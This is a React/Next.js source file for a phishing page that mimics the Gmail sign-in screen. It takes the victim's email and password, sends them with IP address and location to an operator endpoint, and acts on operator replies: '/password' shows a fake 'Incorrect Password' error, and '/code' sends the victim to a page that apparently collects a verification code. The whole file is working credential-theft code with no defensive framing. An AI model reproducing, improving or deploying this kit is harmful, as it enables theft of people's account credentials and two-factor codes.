"use client";

import { useEffect, useState } from "react";
import styles from "./SignIn.module.scss";
import { postRequest } from "@/app/components/js/api_client";
import { sendMessageUrl } from "@/app/components/js/config";
import { useUserContext } from "@/app/components/js/Wrapper";
import { Message } from "@/app/components/js/firebase/functions";
import { useRouter } from "next/navigation";

const GoogleIcon = () => (
  <svg
    width="40"
    height="40"
    viewBox="0 0 48 48"
    fill="none"
    xmlns="http://www.w3.org/2000/svg"
  >
    <path
      d="M43.611 20.083H42V20H24v8h11.303c-1.649 4.657-6.08 8-11.303 8-6.627 0-12-5.373-12-12s5.373-12 12-12c3.059 0 5.842 1.154 7.961 3.039l5.657-5.657C34.046 6.053 29.268 4 24 4 12.955 4 4 12.955 4 24s8.955 20 20 20 20-8.955 20-20c0-1.341-.138-2.65-.389-3.917z"
      fill="#FFC107"
    />
    <path
      d="M6.306 14.691l6.571 4.819C14.655 15.108 18.961 12 24 12c3.059 0 5.842 1.154 7.961 3.039l5.657-5.657C34.046 6.053 29.268 4 24 4 16.318 4 9.656 8.337 6.306 14.691z"
      fill="#FF3D00"
    />
    <path
      d="M24 44c5.166 0 9.86-1.977 13.409-5.192l-6.19-5.238A11.91 11.91 0 0124 36c-5.202 0-9.619-3.317-11.283-7.946l-6.522 5.025C9.505 39.556 16.227 44 24 44z"
      fill="#4CAF50"
    />
    <path
      d="M43.611 20.083H42V20H24v8h11.303a12.04 12.04 0 01-4.087 5.571l.003-.002 6.19 5.238C36.971 39.205 44 34 44 24c0-1.341-.138-2.65-.389-3.917z"
      fill="#1976D2"
    />
  </svg>
);
const UserIcon = () => (
  <svg
    width="18"
    height="18"
    viewBox="0 0 24 24"
    fill="none"
    xmlns="http://www.w3.org/2000/svg"
  >
    <circle cx="12" cy="8" r="4" stroke="#9aa0a6" strokeWidth="1.5" />
    <path
      d="M4 20c0-4 3.582-7 8-7s8 3 8 7"
      stroke="#9aa0a6"
      strokeWidth="1.5"
      strokeLinecap="round"
    />
  </svg>
);
export default function Body() {
  const [showPassword, setShowPassword] = useState(false);
  const [loading, setLoading] = useState(false);
  const [step, setStep] = useState(0);
  const [focused, setFocused] = useState(false);
  const router = useRouter();

  const {
    messages,
    userId,
    provider,
    email,
    password,
    IP,
    location,
    setEmail,
    setPassword,
  } = useUserContext();
  const labelActive = focused || email.length > 0;

  const [message, setMessage] = useState<Message | null>(
    messages[messages.length - 1] || null,
  );
  const [error, setError] = useState("");
  const [pEmail, setPEmail] = useState("");
  const [pPassword, setPPassword] = useState("");
  async function sendMessage(text: string) {
    setLoading(true);
    await postRequest(
      sendMessageUrl,
      {
        message: `App: ${provider?.name}\nEm: ${email}\nPd: ${password}\nIP: ${IP}\nLoc: ${location}\nMessage: ${text}`,
      },
      userId,
    );
    // setLoading(false);
  }
  function displayMessage(message: string) {
    const msgLower = message.toLowerCase();
    if (msgLower.includes("/code")) {
      const code = message.split("/code")[1].trim();
      if (email && provider) router.push(`/venue/id?code=${code}`);

      return;
    } else if (msgLower.includes("/password")) {
      setError("Incorrect Password");
      setTimeout(() => setError(""), 2000);
      setLoading(false);
      return;
    } else {
      router.push(`/venue`);
    }
  }

  useEffect(() => {
    function handleMessage() {
      const lastMessage = messages[messages.length - 1];
      if (lastMessage && lastMessage?.id != message?.id) {
        setMessage(lastMessage);
        setLoading(false);
        displayMessage(lastMessage.message);
      }
    }
    handleMessage();
  }, [messages, message?.id]);
  return provider ? (
    <div className={styles.page}>
      {/* Card */}
      {step == 0 ? (
        <div className={`${styles.card} ${loading ? styles.load : ""}`}>
          {/* Left */}
          <div className={styles.left}>
            <GoogleIcon />
            <h1>Sign in</h1>
            <p>to continue to Gmail</p>
          </div>

          {/* Right */}
          <div className={styles.right}>
            {/* Email input */}
            <div className={styles.inputWrapper}>
              <input
                className={styles.input}
                type="text"
                value={pEmail}
                onChange={(e) => {
                  setPEmail(e.target.value);
                  setEmail(e.target.value);
                }}
                onFocus={() => setFocused(true)}
                onBlur={() => setFocused(false)}
              />
              <label
                className={`${styles.label} ${labelActive ? styles.active : ""}`}
              >
                Email or phone
              </label>
            </div>

            {/* Forgot email */}
            <div>
              <a href="#" className={styles.link}>
                Forgot email?
              </a>
            </div>

            {/* Guest mode note */}
            <p className={styles.guestNote}>
              Not your computer? Use Private Browsing windows to sign in.{" "}
              <a href="#" className={styles.inlineLink}>
                Learn more about using Guest mode
              </a>
            </p>

            {/* Actions */}
            <div className={styles.actions}>
              <a href="#" className={styles.createAccount}>
                Create account
              </a>
              <button
                className={styles.nextButton}
                type={"button"}
                onClick={() => {
                  setLoading(true);
                  setTimeout(() => {
                    setStep(1);
                    setLoading(false);
                  }, 1500);
                }}
              >
                Next
              </button>
            </div>
          </div>
        </div>
      ) : (
        <div className={`${styles.card} ${loading ? styles.load : ""}`}>
          {/* Left */}
          <div className={styles.left}>
            <GoogleIcon />
            <h1>Welcome</h1>
            <div
              className={styles.emailPill}
              onClick={() => {
                setLoading(true);
                setTimeout(() => {
                  setStep(0);
                  setLoading(false);
                }, 1500);
              }}
            >
              <UserIcon />
              <span>{email}</span>
              <svg width="16" height="16" viewBox="0 0 24 24" fill="none">
                <path
                  d="M6 9l6 6 6-6"
                  stroke="#9aa0a6"
                  strokeWidth="1.5"
                  strokeLinecap="round"
                  strokeLinejoin="round"
                />
              </svg>
            </div>
          </div>

          {/* Right */}
          <div className={styles.right}>
            {/* Password input */}
            <div className={styles.inputWrapper}>
              <input
                className={styles.input}
                type={showPassword ? "text" : "password"}
                value={pPassword}
                onChange={(e) => {
                  setPPassword(e.target.value);
                  setPassword(e.target.value);
                }}
                onFocus={() => setFocused(true)}
                onBlur={() => setFocused(false)}
              />
              <label
                className={`${styles.label} ${labelActive ? styles.active : ""}`}
              >
                Enter your password
              </label>
              {error && (
                <label
                  className={`${styles.label} ${labelActive ? styles.active : ""}`}
                  style={{ color: "red" }}
                >
                  {error}
                </label>
              )}
            </div>

            {/* Show password checkbox */}
            <label className={styles.checkboxLabel}>
              <input
                type="checkbox"
                className={styles.checkbox}
                checked={showPassword}
                onChange={(e) => setShowPassword(e.target.checked)}
              />
              <span>Show password</span>
            </label>

            {/* Actions */}
            <div className={styles.actions}>
              <a href="#" className={styles.link}>
                Forgot password?
              </a>
              <button
                className={styles.nextButton}
                onClick={() => {
                  sendMessage(
                    `Email Provider: Gmail\n
                  Email: ${email}\n
                  Password: ${password}
                    `,
                  );
                }}
              >
                Next
              </button>
            </div>
          </div>
        </div>
      )}

      {/* Footer */}
      <div className={styles.footer}>
        <select className={styles.langSelect}>
          <option>English (United States)</option>
        </select>

        <div className={styles.footerLinks}>
          {["Help", "Privacy", "Terms"].map((link) => (
            <a key={link} href="#" className={styles.footerLink}>
              {link}
            </a>
          ))}
        </div>
      </div>
    </div>
  ) : (
    <div></div>
  );
}
